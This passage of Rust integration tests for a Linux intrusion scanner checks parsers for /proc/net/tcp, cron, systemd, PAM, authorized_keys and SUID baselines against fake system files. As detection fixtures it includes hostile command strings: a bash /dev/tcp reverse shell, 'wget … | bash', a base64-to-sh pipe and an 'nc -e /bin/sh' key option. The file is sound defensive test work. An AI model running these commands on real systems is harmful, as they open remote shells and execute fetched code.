//! Integration tests with made-up /proc, /etc and systemd files in a temporary folder (tempfile).
//! Nothing on the real system is read or changed.

use scanner::baseline::{self, Baseline};
use scanner::config::{glob_match, Config};
use scanner::external_tools::{parse_debsums, parse_lynis};
use scanner::modules::common::analyze_command;
use scanner::modules::net_proc::{
    encode_hex_addr, missing_from_proc, parse_hex_addr, parse_proc_net, parse_sched_debug, parse_ss_listeners,
    stays_hidden, Listener, Proto,
};
use scanner::modules::persistence::{parse_authorized_key, parse_cron_line, parse_pam_line, parse_unit};
use scanner::modules::{fs_perms, proc_audit, Collector, ScanCtx};
use scanner::procinfo::{parse_stat, read_proc, snapshot};
use scanner::sandbox;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::collections::BTreeSet;
use std::fs;
use std::net::SocketAddr;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;
use std::time::Duration;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn opts(modules: &[ModuleId]) -> ScanOptions {
    ScanOptions { modules: modules.to_vec(), ..ScanOptions::default() }
}

// ------------------------------------------------------------ /proc/net/tcp

#[test]
fn hex_addresses_round_trip_ipv4_and_ipv6() {
    for s in ["127.0.0.1:53", "10.0.0.5:4444", "0.0.0.0:0", "[::1]:631", "[2001:db8::42]:443", "[::ffff:192.0.2.1]:22"]
    {
        let a: SocketAddr = s.parse().expect("address");
        let v6 = matches!(a, SocketAddr::V6(_));
        assert_eq!(parse_hex_addr(&encode_hex_addr(&a), v6).expect("parse"), a, "{s}");
    }
}

#[test]
fn parses_kernel_style_proc_net_tcp() {
    // what loopback DNS looks like in a real /proc/net/tcp on x86_64 (little-endian)
    let text = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 3500007F:0035 00000000:0000 0A 00000000:00000000 00:00000000 00000000   991        0 21345 1 0000000000000000 100 0 0 10 5\n\
   1: 0500000A:A8CA 42710FCB:115C 01 00000000:00000000 02:000A7D9A 00000000  1000        0 99887 2 0000000000000000 20 4 30 10 -1\n\
   2: broken line\n";
    let (entries, bad) = parse_proc_net(text, Proto::Tcp);
    assert_eq!(bad, 1, "the broken line should be counted, not crash");
    assert_eq!(entries.len(), 2);
    assert_eq!(entries[0].local.to_string(), "127.0.0.53:53");
    assert!(entries[0].is_listening());
    assert_eq!(entries[0].uid, 991);
    assert_eq!(entries[1].local.to_string(), "10.0.0.5:43210");
    assert_eq!(entries[1].remote.to_string(), "203.15.113.66:4444");
    assert_eq!(entries[1].remote.port(), 4444);
    assert!(entries[1].is_established());
    assert_eq!(entries[1].inode, 99887);
}

#[test]
fn parses_ipv6_listener() {
    let text = "header\n   0: 00000000000000000000000000000000:0016 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1234 1 0 100 0 0 10 0\n";
    let (e, bad) = parse_proc_net(text, Proto::Tcp6);
    assert_eq!(bad, 0);
    assert_eq!(e[0].local.to_string(), "[::]:22");
}

#[test]
fn parses_sched_debug_and_ss() {
    // as the kernel prints it: the name right-aligned to 15, the PID to 5, under the header's `task` and `PID`
    let sched = "cpu#0\nrunnable tasks:\n S            task   PID       tree-key  switches  prio\n------\n S         systemd     1    1234.567      5000   120\n >R        my prog  4101      22.500         3   120\n";
    let pids = parse_sched_debug(sched);
    assert!(pids.contains(&1) && pids.contains(&4101), "{pids:?}");
    let ss = "tcp   LISTEN 0      128          0.0.0.0:22        0.0.0.0:*\nudp   UNCONN 0      0      127.0.0.53%lo:53         0.0.0.0:*\n";
    let set = parse_ss_listeners(ss);
    let v4 = Some("0.0.0.0".parse().expect("ip"));
    assert!(set.contains(&Listener::new("tcp", v4, 22)) && set.contains(&Listener::new("udp", None, 53)));
}

fn ports(list: &[(&str, u16)]) -> BTreeSet<Listener> {
    list.iter()
        .map(|(proto, port)| Listener::new(proto, (*proto == "tcp").then(|| "0.0.0.0".parse().expect("ip")), *port))
        .collect()
}

#[test]
fn ss_port_counts_as_hidden_only_when_proc_has_no_line_for_it() {
    // udp port 33101 connected to a peer meanwhile; tcp port 4444 has only a connection, no listener
    let udp =
        "header\n   0: 0500000A:814D 0100007F:0035 01 00000000:00000000 00:00000000 00000000  1000        0 11 2 0 0\n";
    let tcp =
        "header\n   0: 0500000A:115C 42710FCB:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 12 2 0 0\n";
    let mut sockets = parse_proc_net(udp, Proto::Udp).0;
    sockets.extend(parse_proc_net(tcp, Proto::Tcp).0);
    let ss = ports(&[("udp", 33101), ("tcp", 4444), ("udp", 5000)]);
    assert_eq!(missing_from_proc(&ss, &sockets), ports(&[("tcp", 4444), ("udp", 5000)]));
}

#[test]
fn short_lived_sockets_are_not_reported_as_hidden() {
    // gone at the second check
    let mut looks = vec![ports(&[("udp", 33101)]), ports(&[])].into_iter();
    let (hidden, passing) = stays_hidden(Duration::ZERO, || looks.next()).expect("looks");
    assert!(hidden.is_empty());
    assert_eq!(passing, 1);

    // one stays hidden through all three checks, the others come and go
    let mut looks = vec![
        ports(&[("tcp", 31337), ("udp", 33101)]),
        ports(&[("tcp", 31337), ("udp", 40000)]),
        ports(&[("tcp", 31337), ("udp", 33101)]),
    ]
    .into_iter();
    let (hidden, passing) = stays_hidden(Duration::ZERO, || looks.next()).expect("looks");
    assert_eq!(hidden, ports(&[("tcp", 31337)]));
    assert_eq!(passing, 1);

    // a failed check reports nothing
    assert!(stays_hidden(Duration::ZERO, || None::<BTreeSet<Listener>>).is_none());
}

// ------------------------------------------------------------ processes

#[test]
fn stat_with_spaces_and_parens_in_name() {
    let (comm, state, ppid, flags) = parse_stat("4242 (evil (x) name) S 1 4242 4242 0 -1 2097152 0 0").expect("stat");
    assert_eq!(comm, "evil (x) name");
    assert_eq!(state, 'S');
    assert_eq!(ppid, 1);
    assert_eq!(flags, 0x0020_0000);
}

#[test]
fn detects_deleted_binary_and_tmp_exe() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/proc/77/stat", "77 (x) S 1 77 77 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/77/status", "Name:\tx\nTgid:\t77\nPPid:\t1\nUid:\t0\t0\t0\t0\n");
    write(root, "/proc/77/cmdline", "/tmp/x\0");
    symlink("/tmp/x (deleted)", root.join("proc/77/exe")).expect("symlink");
    fs::create_dir_all(root.join("proc/77/fd")).expect("fd");
    symlink("socket:[555]", root.join("proc/77/fd/3")).expect("fd link");

    let sys = SysRoot::new(root);
    let p = read_proc(&sys, 77).expect("process");
    assert!(p.exe_deleted());
    assert_eq!(p.exe_path(), Some("/tmp/x"));
    assert_eq!(p.socket_fds, vec![(3, 555)]);

    let cfg = Config::default();
    let procs = snapshot(&sys);
    let ctx = ScanCtx {
        sys: &sys,
        cfg: &cfg,
        deep_pid_scan: false,
        wallet_watch_secs: 0,
        privileged: true,
        processes: &procs,
        accounts: scanner::procinfo::read_accounts(&sys),
    };
    let mut col = Collector::default();
    proc_audit::run(&ctx, &mut col);
    let rules: Vec<&str> = col.findings.iter().map(|f| f.rule.as_str()).collect();
    assert!(rules.contains(&"PROC-DELETED"), "{rules:?}");
    assert!(rules.contains(&"PROC-TMP-EXE"), "{rules:?}");
    let deleted = col.findings.iter().find(|f| f.rule == "PROC-DELETED").expect("finding");
    // running from a temporary folder and deleted from disk is the clearest sign there is
    assert_eq!(deleted.severity, Severity::Critical);
}

#[test]
fn missing_proc_files_never_panic() {
    let dir = tempfile::tempdir().expect("tempdir");
    // a completely empty root: no /proc files at all
    let sys = SysRoot::new(dir.path());
    let report = run_scan(&sys, &Config::default(), &ScanOptions::default(), &|_| {});
    assert!(report.notes.iter().any(|n| n.contains("/proc/net/tcp")), "{:?}", report.notes);
    assert_eq!(report.summary.critical, 0);
}

// ------------------------------------------------------------ SUID and baseline

#[test]
fn suid_diff_flags_new_file_as_critical() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/usr/bin/passwd", "x");
    fs::set_permissions(root.join("usr/bin/passwd"), fs::Permissions::from_mode(0o4755)).expect("chmod");

    let sys = SysRoot::new(root);
    let cfg = Config::default();
    let first = run_scan(&sys, &cfg, &opts(&[ModuleId::FsPerms]), &|_| {});
    assert_eq!(first.inventory.suid.len(), 1);
    assert!(first.findings.iter().all(|f| f.severity < Severity::Critical));
    let base_path = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&base_path).expect("save");

    // a new SUID file, and changed content in the old one
    write(root, "/usr/local/bin/backdoor", "y");
    fs::set_permissions(root.join("usr/local/bin/backdoor"), fs::Permissions::from_mode(0o4755)).expect("chmod");
    write(root, "/usr/bin/passwd", "changed");
    fs::set_permissions(root.join("usr/bin/passwd"), fs::Permissions::from_mode(0o4755)).expect("chmod");

    let o = ScanOptions { baseline_compare: Some(base_path), ..opts(&[ModuleId::FsPerms]) };
    let second = run_scan(&sys, &cfg, &o, &|_| {});
    let new = second.findings.iter().find(|f| f.rule == "BASE-SUID-NEW").expect("new SUID file");
    assert_eq!(new.severity, Severity::Critical);
    assert!(new.title.contains("/usr/local/bin/backdoor"));
    assert!(second.has_rule("BASE-SUID-CHANGED"));
    assert_eq!(second.findings[0].severity, Severity::Critical, "the report should be sorted with Critical first");
}

#[test]
fn baseline_compare_skips_modules_not_scanned() {
    let b = Baseline {
        format_version: 1,
        created_at: "then".into(),
        hostname: "h".into(),
        kernel: "k".into(),
        os: "o".into(),
        scanner_version: "0".into(),
        modules: vec!["persistence".into()],
        suid: vec![],
        listeners: vec![],
        persistence_files: Default::default(),
        held_back: Default::default(),
        accounts: vec![],
        boot: Default::default(),
        desktop: None,
        ssh_keys: None,
        bluetooth: None,
        peripherals: None,
        addons: None,
        editor_plugins: None,
        local_packages: None,
        firewall_rules: None,
        installed_packages: None,
        package_sums: None,
        home_programs: None,
        capabilities: None,
        enabled_units: None,
        local_programs: None,
        shell_addons: None,
    };
    let (f, notes) = baseline::compare(&b, &Default::default(), &["fs_perms".to_string()]);
    assert!(f.is_empty());
    assert!(notes.iter().any(|n| n.contains("SUID")));
}

#[test]
fn fs_walk_skips_virtual_paths() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/proc/1/fake", "x");
    fs::set_permissions(root.join("proc/1/fake"), fs::Permissions::from_mode(0o4755)).expect("chmod");
    let sys = SysRoot::new(root);
    let cfg = Config::default();
    let ctx = ScanCtx {
        sys: &sys,
        cfg: &cfg,
        deep_pid_scan: false,
        wallet_watch_secs: 0,
        privileged: true,
        processes: &[],
        accounts: scanner::procinfo::read_accounts(&sys),
    };
    let mut col = Collector::default();
    fs_perms::run(&ctx, &mut col);
    assert!(col.inventory.suid.is_empty(), "/proc should be skipped");
}

// ------------------------------------------------------------ systemd, cron, ssh, pam

#[test]
fn systemd_unit_with_tmp_exec_is_flagged() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/systemd/system/dummy.service", "[Service]\nExecStart=-/dev/shm/.x \\\n  --daemon\n");
    symlink("../dummy.service", {
        fs::create_dir_all(root.join("etc/systemd/system/multi-user.target.wants")).expect("mkdir");
        root.join("etc/systemd/system/multi-user.target.wants/dummy.service")
    })
    .expect("symlink");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::Persistence]), &|_| {});
    let f = report.findings.iter().find(|f| f.rule == "PERS-SYSTEMD-EXEC").expect("finding");
    assert_eq!(f.severity, Severity::Critical);
    assert!(f.evidence.contains("enabled"));
    assert!(report.inventory.units.iter().any(|u| u.name == "dummy.service" && u.enabled));
}

#[test]
fn unit_parser_handles_continuations() {
    let e = parse_unit("[Service]\n# kommentar\nExecStart=/bin/echo a \\\n  b\nUser=nobody\n");
    assert_eq!(e[0], ("Service".into(), "ExecStart".into(), "/bin/echo a  b".into()));
    assert_eq!(e[1].1, "User");
}

#[test]
fn cron_lines() {
    assert_eq!(parse_cron_line("MAILTO=root", true), None);
    let (s, u, c) = parse_cron_line("*/5 * * * * root curl x | sh", true).expect("line");
    assert_eq!((s.as_str(), u.as_deref(), c.as_str()), ("*/5 * * * *", Some("root"), "curl x | sh"));
    let (s, u, c) = parse_cron_line("@reboot /home/a/.x", false).expect("line");
    assert_eq!((s.as_str(), u, c.as_str()), ("@reboot", None, "/home/a/.x"));
}

#[test]
fn command_analysis() {
    let cfg = Config::default();
    let sev = |c: &str| analyze_command(c, &cfg).iter().map(|i| i.severity).max();
    assert_eq!(sev("/usr/sbin/sshd -D"), None);
    assert_eq!(sev("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"), Some(Severity::Critical));
    assert_eq!(sev("echo aGk= | base64 -d | sh"), Some(Severity::Critical));
    assert_eq!(sev("wget -qO- http://x/y | bash"), Some(Severity::Critical));
    assert_eq!(sev("/tmp/update.sh"), Some(Severity::High));
    assert_eq!(sev("python3 -c 'import socket,pty;s=socket.socket()'"), Some(Severity::Critical));
}

#[test]
fn authorized_keys_options_and_comment() {
    let k = parse_authorized_key("command=\"nc -e /bin/sh 1.2.3.4 1\",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl").expect("key");
    assert_eq!(k.option("command"), Some("nc -e /bin/sh 1.2.3.4 1"));
    assert!(k.has_option("no-pty"));
    assert_eq!(k.comment, "");
    assert!(k.fingerprint().expect("fingerprint").starts_with("SHA256:"));
    let k2 = parse_authorized_key(
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl anna@laptop",
    )
    .expect("key");
    assert_eq!(k2.comment, "anna@laptop");
    assert!(parse_authorized_key("# kommentar").is_none());
}

#[test]
fn pam_lines() {
    let (t, c, m, a) = parse_pam_line("auth\t[success=1 default=ignore]\tpam_unix.so nullok").expect("line");
    assert_eq!((t.as_str(), c.as_str(), m.as_str()), ("auth", "[success=1 default=ignore]", "pam_unix.so"));
    assert_eq!(a, vec!["nullok".to_string()]);
    assert!(parse_pam_line("@include common-auth").is_none());
}

#[test]
fn whitelist_glob_and_toml_round_trip() {
    assert!(glob_match("/usr/lib/*/chrome-sandbox", "/usr/lib/app/chrome-sandbox"));
    assert!(!glob_match("/usr/lib/*/chrome-sandbox", "/usr/lib/a/b/chrome-sandbox"));
    let cfg = Config::default();
    let text = cfg.to_toml().expect("toml");
    let back: Config = toml::from_str(&text).expect("parse");
    assert_eq!(back, cfg);
    let partial: Config = toml::from_str("allowed_listen_ports = [\"tcp/8080\"]").expect("partial");
    assert!(partial.is_listen_allowed("tcp", 8080));
    assert!(!partial.allowed_suid.is_empty(), "missing fields should get default values");
}

// ------------------------------------------------------------ external tools

#[test]
fn debsums_and_friends_parse() {
    let f = parse_debsums(
        "/usr/bin/ls\n/usr/share/doc/x/README\n",
        "debsums: missing file /usr/share/man/man1/a.1.gz (from a package)\n",
    );
    assert_eq!(f.len(), 3);
    assert!(f.iter().any(|x| x.rule == "EXT-DEBSUMS-CHANGED" && x.severity == Severity::Critical));
    assert!(f.iter().any(|x| x.rule == "EXT-DEBSUMS-CHANGED" && x.severity == Severity::Low));
    assert!(f.iter().any(|x| x.rule == "EXT-DEBSUMS-MISSING"));
    assert_eq!(parse_lynis("", "warning[]=SSH-7408|Root login|\nsuggestion[]=X|y|\n").len(), 2);
}

#[test]
fn removed_tools_say_so() {
    use scanner::external_tools::Tool;
    assert_eq!(Tool::ALL.map(|t| t.binary()), ["debsums", "lynis"]);
    for name in ["chkrootkit", "RKHunter"] {
        assert!(name.parse::<Tool>().expect_err("removed").contains("no longer run"));
    }
    assert_eq!("Lynis".parse::<Tool>(), Ok(Tool::Lynis));
}

#[test]
fn nfs_callback_listener_is_low_and_shared_socket_reported_once() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    write(
        root,
        "/proc/net/tcp",
        &format!(
            "{hdr}   0: 00000000:A873 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 23931 1 0 100 0 0 10 0\n   1: 00000000:006F 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 16439 1 0 100 0 0 10 0\n"
        ),
    );
    write(root, "/proc/mounts", "fileserver:/export/data /mnt/data nfs4 rw,vers=4.0 0 0\n");
    // the kernel thread [NFSv4 callback]
    write(root, "/proc/3243/stat", "3243 (NFSv4 callback) S 2 0 0 0 -1 2129984 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/3243/status", "Name:\tNFSv4 callback\nTgid:\t3243\nPPid:\t2\nUid:\t0\t0\t0\t0\n");
    // systemd (PID 1) and rpcbind share port 111 through socket activation
    for (pid, comm, exe, uid) in
        [(1u32, "systemd", "/usr/lib/systemd/systemd", 0u32), (885, "rpcbind", "/usr/sbin/rpcbind", 113)]
    {
        write(
            root,
            &format!("/proc/{pid}/stat"),
            &format!("{pid} ({comm}) S 1 0 0 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n"),
        );
        write(
            root,
            &format!("/proc/{pid}/status"),
            &format!("Name:\t{comm}\nTgid:\t{pid}\nPPid:\t1\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\n"),
        );
        write(root, &format!("/proc/{pid}/cmdline"), &format!("{exe}\0"));
        symlink(exe, root.join(format!("proc/{pid}/exe"))).expect("exe");
        fs::create_dir_all(root.join(format!("proc/{pid}/fd"))).expect("fd");
        symlink("socket:[16439]", root.join(format!("proc/{pid}/fd/5"))).expect("sock");
    }
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::NetProc]), &|_| {});
    let orphan = report.findings.iter().find(|f| f.rule == "NET-ORPHAN-LISTEN").expect("orphan");
    assert_eq!(orphan.severity, Severity::Info, "{}", orphan.description);
    let p111: Vec<_> = report.findings.iter().filter(|f| f.rule == "NET-LISTEN-UNKNOWN").collect();
    assert_eq!(p111.len(), 1, "{p111:?}");
    assert!(p111[0].title.contains("rpcbind"), "{}", p111[0].title);
}

#[test]
fn whitelist_port_ranges_trusted_processes_and_hidden_findings() {
    let cfg = Config::default();
    assert!(cfg.is_listen_allowed("udp", 1716), "KDE Connect range");
    assert!(cfg.is_listen_allowed("tcp", 1764));
    assert!(!cfg.is_listen_allowed("tcp", 1765));
    assert!(!cfg.is_listen_allowed("udp", 22));
    assert!(cfg.is_listen_process_allowed("avahi-daemon", Some("/usr/sbin/avahi-daemon")));
    assert!(
        !cfg.is_listen_process_allowed("avahi-daemon", Some("/tmp/avahi-daemon")),
        "a copy outside /usr is not trusted"
    );
    assert!(!cfg.is_listen_process_allowed("rpcbind", Some("/usr/sbin/rpcbind")), "rpcbind exposure is still reported");
    assert!(
        cfg.is_listen_process_allowed("firefox-esr", Some("/usr/lib/firefox-esr/firefox-esr")),
        "browser UDP ports are normal"
    );

    let f = scanner::Finding::new(
        Severity::Low,
        "persistence",
        "PERS-SYSTEMD-LOCAL",
        "Locally created systemd unit: x.service",
    );
    let mut hidden = Config::default();
    assert!(!hidden.suppresses(&f));
    hidden.ignore_findings.push(Config::finding_key(&f));
    assert!(hidden.suppresses(&f));
    let back: Config = toml::from_str(&hidden.to_toml().expect("toml")).expect("parse");
    assert!(back.suppresses(&f), "hidden findings survive saving and loading");
}

#[test]
fn verdict_follows_the_worst_finding() {
    use scanner::report::{Report, VerdictLevel};
    let mut r = Report { running_as_root: true, scan_root: "/".into(), ..Report::default() };
    r.finalize();
    assert_eq!(r.verdict().level, VerdictLevel::Clean);
    r.findings.push(scanner::Finding::new(Severity::Medium, "m", "X", "t"));
    r.finalize();
    assert_eq!(r.verdict().level, VerdictLevel::Minor);
    r.findings.push(scanner::Finding::new(Severity::Critical, "m", "Y", "t"));
    r.finalize();
    let v = r.verdict();
    assert_eq!(v.level, VerdictLevel::Alarm);
    assert!(r.to_text(false).contains("VERDICT:"));
    let html = r.to_html();
    assert!(html.starts_with("<!doctype html>") && !html.contains("<script"));
    let line = r.summary_line();
    assert!(line.starts_with("ALARM ") && !line.contains('\n') && line.contains("1 critical"), "{line}");
}

#[test]
fn commands_that_need_root_get_sudo() {
    use scanner::verify::Verify;
    let root = |v: Verify| v.as_root().text();
    assert_eq!(root(Verify::cmd("lynis show details PKGS-7392")), "sudo lynis show details PKGS-7392");
    assert_eq!(root(Verify::cmd("ls -l").arg("/proc/12/exe")), "sudo ls -l /proc/12/exe");
    assert_eq!(root(Verify::cmd("ls -l /proc/12/exe /proc/12/cwd")), "sudo ls -l /proc/12/exe /proc/12/cwd");
    assert_eq!(root(Verify::cmd("ss -tulpn | grep ':111 '")), "sudo ss -tulpn | grep ':111 '");
    assert_eq!(root(Verify::cmd("cat /sys/module/x; rpcinfo -p")), "cat /sys/module/x; rpcinfo -p");
    assert_eq!(root(Verify::cmd("cat /sys/module/x; debsums -c")), "cat /sys/module/x; sudo debsums -c");
    assert_eq!(root(Verify::cmd("echo x | sudo tee /etc/f")), "echo x | sudo tee /etc/f", "already sudo");
    assert_eq!(root(Verify::cmd("dpkg -S /usr/bin/ls")), "dpkg -S /usr/bin/ls");
}

#[test]
fn sudo_is_added_by_the_commands_own_parts_not_by_looking_in_the_text() {
    use scanner::verify::{words, Line, Verify};
    // "visudo" holds the word sudo, and so does a path under /etc/sudoers.d: visudo still needs it
    let visudo: Line = Verify::cmd("visudo -c -f").arg("/etc/sudoers.d/team").into();
    assert_eq!(visudo.sudoized().as_str(), "sudo visudo -c -f /etc/sudoers.d/team");
    // a value from the system that holds "; " or " && " or "sudo" stays one word and is never cut or searched
    let odd = "x; debsums -c && sudo y";
    let line: Line = Verify::cmd("stat").arg(odd).into();
    assert_eq!(line.sudoized().as_str(), line.as_str(), "stat of a file needs no root");
    let line: Line = Verify::cmd("ls -l /proc/1/").arg(odd).into();
    let rooted = line.sudoized();
    assert!(rooted.as_str().starts_with("sudo ls -l /proc/1/ '"), "{}", rooted.as_str());
    assert_eq!(rooted.as_str().matches("sudo").count(), 2, "one sudo added, the one in the value is its own");
    // the words are what the parts say, after sudo is added
    let intended = rooted.intended_words().expect("words").to_vec();
    assert_eq!(words(rooted.as_str()).expect("split"), intended);
    assert_eq!(intended.last().map(String::as_str), Some(odd));
    // a command after a join gets its own
    let two: Line = Verify::cmd("cat /sys/x").then(Verify::cmd("debsums -c").arg(odd)).into();
    assert!(two.sudoized().as_str().contains("; sudo debsums -c "), "{}", two.sudoized().as_str());
    // a line read back from a saved report is not guessed at
    let saved: Line = serde_json::from_str("\"lynis audit system\"").expect("read");
    assert_eq!(saved.sudoized().as_str(), "lynis audit system");
}

#[test]
fn lynis_warnings_explain_and_use_sudo() {
    let f = parse_lynis("", "warning[]=PKGS-7392|Found one or more vulnerable packages.|\n");
    assert_eq!(f[0].verify[0], "sudo lynis show details PKGS-7392");
    assert!(f[0].description.contains("updates"), "{}", f[0].description);
}

#[test]
fn parses_apt_simulation_and_marks_security_updates() {
    use scanner::modules::updates::parse_apt_simulation;
    let out = "Reading package lists...\nInst libssl3t64 [3.5.1-1] (3.5.1-1+deb13u1 Debian-Security:13/stable-security [amd64])\nInst htop [3.4.0-1] (3.4.1-1 Debian:13.1/stable [amd64])\nInst newdep (1.0 Debian:13.1/stable [amd64])\nConf libssl3t64 (3.5.1-1+deb13u1 Debian-Security:13/stable-security [amd64])\n";
    let p = parse_apt_simulation(out);
    assert_eq!(p.len(), 3);
    assert!(p[0].security && !p[1].security);
    assert_eq!(p[0].old.as_deref(), Some("3.5.1-1"));
    assert_eq!(p[0].new, "3.5.1-1+deb13u1");
    assert_eq!(p[2].old, None);
}

#[test]
fn automatic_baseline_is_saved_once_and_not_on_a_dirty_scan() {
    use scanner::autobaseline::{auto_save_to, AutoBaseline};
    use scanner::report::Report;
    let dir = tempfile::tempdir().expect("tempdir");
    let target = dir.path().join("state/baseline.json");
    let mut r = Report {
        running_as_root: true,
        scan_root: "/".into(),
        modules: ModuleId::CORE.iter().map(|m| m.id().to_string()).collect(),
        ..Report::default()
    };
    r.finalize();

    // not root: nothing saved, with a reason
    let mut user = r.clone();
    user.running_as_root = false;
    assert!(matches!(auto_save_to(&user, &target), AutoBaseline::Skipped(_)));
    // incomplete scan
    let mut partial = r.clone();
    partial.modules.pop();
    assert!(matches!(auto_save_to(&partial, &target), AutoBaseline::Skipped(_)));
    // serious findings: no baseline of a possibly compromised system
    let mut dirty = r.clone();
    dirty.findings.push(scanner::Finding::new(Severity::Critical, "m", "X", "t"));
    dirty.finalize();
    assert!(matches!(auto_save_to(&dirty, &target), AutoBaseline::Skipped(_)));
    assert!(!target.exists());
    // clean, complete, root: saved; a second time nothing is needed
    assert_eq!(auto_save_to(&r, &target), AutoBaseline::Saved(target.clone()));
    assert!(Baseline::load(&target).is_ok());
    assert_eq!(auto_save_to(&r, &target), AutoBaseline::NotNeeded);
}

fn md5_of(data: &str) -> String {
    use md5::{Digest, Md5};
    Md5::digest(data.as_bytes()).iter().map(|b| format!("{b:02x}")).collect()
}

fn suid(root: &Path, path: &str, content: &str) {
    write(root, path, content);
    fs::set_permissions(root.join(path.trim_start_matches('/')), fs::Permissions::from_mode(0o4755)).expect("chmod");
}

#[test]
fn apt_upgrades_are_verified_and_only_other_changes_are_flagged() {
    use scanner::autobaseline::refresh_upgraded;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    suid(&root, "/usr/bin/passwd", "passwd v1");
    suid(&root, "/usr/bin/su", "su v1");
    suid(&root, "/usr/bin/mount", "mount v1");
    write(&root, "/etc/pam.d/common-auth", "auth required pam_unix.so\n");
    let sys = SysRoot::new(&root);
    let o = opts(&[ModuleId::FsPerms, ModuleId::Persistence]);
    let mut first = run_scan(&sys, &Config::default(), &o, &|_| {});
    first.generated_at = "2026-01-01 00:00:00 +0000".into();
    let base = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&base).expect("save");

    // passwd: a real upgrade (new content, new package checksum, log entry)
    suid(&root, "/usr/bin/passwd", "passwd v2");
    // su: changed by someone, while the package ships something else
    suid(&root, "/usr/bin/su", "su with a backdoor");
    // a new SUID file nobody owns
    suid(&root, "/usr/bin/zz-unknown", "x");
    // a SUID bit set by hand on a packaged program that apt did not touch
    suid(&root, "/usr/bin/ping6x", "ping");
    // a config file changed by a package upgrade (conffile checksum in the status file)
    write(&root, "/etc/pam.d/common-auth", "auth required pam_unix.so nullok\n");
    write(&root, "/var/lib/dpkg/info/passwd.md5sums", &format!("{}  usr/bin/passwd\n", md5_of("passwd v2")));
    write(&root, "/var/lib/dpkg/info/util-linux.md5sums", &format!("{}  bin/su\n", md5_of("su v1")));
    write(&root, "/var/lib/dpkg/info/iputils-ping.md5sums", &format!("{}  usr/bin/ping6x\n", md5_of("ping")));
    write(&root, "/var/lib/dpkg/status", &format!("Package: libpam-runtime\nStatus: install ok installed\nConffiles:\n /etc/pam.d/common-auth {}\nDescription: x\n", md5_of("auth required pam_unix.so nullok\n")));
    write(&root, "/var/log/dpkg.log", "2026-06-01 10:00:00 upgrade passwd:amd64 1:4.17-1 1:4.17-2\n2026-06-01 10:00:01 upgrade util-linux:amd64 2.41-1 2.41-2\n2026-06-01 10:00:02 upgrade libpam-runtime:all 1.7-1 1.7-2\n");
    // the apt run that did it: the SUID files were written while it ran
    write(&root, "/var/log/apt/history.log", "Start-Date: 2026-06-01  10:00:00\nCommandline: apt-get upgrade\nUpgrade: passwd:amd64 (1:4.17-1, 1:4.17-2), util-linux:amd64 (2.41-1, 2.41-2)\nEnd-Date: 2099-01-01  00:00:00\n");

    let o = ScanOptions { baseline_compare: Some(base.clone()), ..o };
    let report = run_scan(&sys, &Config::default(), &o, &|_| {});
    let find = |rule: &str, path: &str| report.findings.iter().find(|f| f.rule == rule && f.evidence.contains(path));

    assert!(find("BASE-SUID-CHANGED", "/usr/bin/passwd").is_none(), "verified upgrade is not flagged");
    assert!(report.upgraded_files.iter().any(|p| p == "/usr/bin/passwd"), "{:?}", report.upgraded_files);
    assert!(find("BASE-PERSIST-CHANGED", "/etc/pam.d/common-auth").is_none(), "upgraded conffile is not flagged");
    assert!(report.notes.iter().any(|n| n.contains("verified against their package")), "{:?}", report.notes);

    let su = find("BASE-SUID-CHANGED", "/usr/bin/su").expect("tampered su");
    assert_eq!(su.severity, Severity::Critical);
    assert!(su.description.contains("does NOT match"), "{}", su.description);
    let unknown = find("BASE-SUID-NEW", "/usr/bin/zz-unknown").expect("unowned");
    assert_eq!(unknown.severity, Severity::Critical);
    assert!(unknown.description.contains("no installed package"), "{}", unknown.description);
    let hand = find("BASE-SUID-NEW", "/usr/bin/ping6x").expect("chmod by hand");
    assert_eq!(hand.severity, Severity::Critical);
    assert!(hand.description.contains("by hand"), "{}", hand.description);

    // nothing is recorded while the same scan finds tampering: it would look normal
    assert_eq!(refresh_upgraded(&report, &base).expect("refresh"), 0);
    let held = run_scan(&sys, &Config::default(), &o, &|_| {});
    assert!(held.upgraded_files.iter().any(|p| p == "/usr/bin/passwd"), "still verified, not taken in");
    // the tampering undone (here: unexplained files removed, su restored): the verified files are
    // recorded in the baseline, so they are not reported again
    suid(&root, "/usr/bin/su", "su v1");
    for gone in ["usr/bin/zz-unknown", "usr/bin/ping6x"] {
        fs::remove_file(root.join(gone)).expect("remove");
    }
    // (created with the test's umask: only its owner may write PAM's settings)
    fs::set_permissions(root.join("etc/pam.d/common-auth"), fs::Permissions::from_mode(0o644)).expect("chmod");
